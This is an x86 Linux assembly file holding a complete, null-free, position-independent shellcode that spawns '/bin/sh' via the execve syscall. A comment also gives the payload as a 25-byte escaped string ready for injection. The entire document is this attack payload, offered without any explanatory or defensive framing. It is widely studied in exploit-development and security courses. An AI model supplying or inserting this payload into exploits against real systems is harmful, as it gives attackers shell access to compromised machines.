; Position-independent execve shellcode (null-free)
section .text
    global _start

_start:
    ; execve("/bin//sh", ["/bin//sh", NULL], NULL)
    xor eax, eax        ; zero out eax
    push eax            ; NULL terminator
    
    ; Push "/bin//sh" in reverse (4 bytes at a time)
    push 0x68732f2f     ; "hs//"
    push 0x6e69622f     ; "nib/"
    
    mov ebx, esp        ; ebx = pointer to "/bin//sh"
    
    push eax            ; NULL for argv[1]
    push ebx            ; argv[0] = "/bin//sh"
    mov ecx, esp        ; ecx = argv
    
    xor edx, edx        ; edx = NULL (envp)
    
    mov al, 0x0b        ; sys_execve (avoid null bytes)
    int 0x80

; Shellcode bytes (25 bytes):
; \x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e
; \x89\xe3\x50\x53\x89\xe1\x31\xd2\xb0\x0b\xcd\x80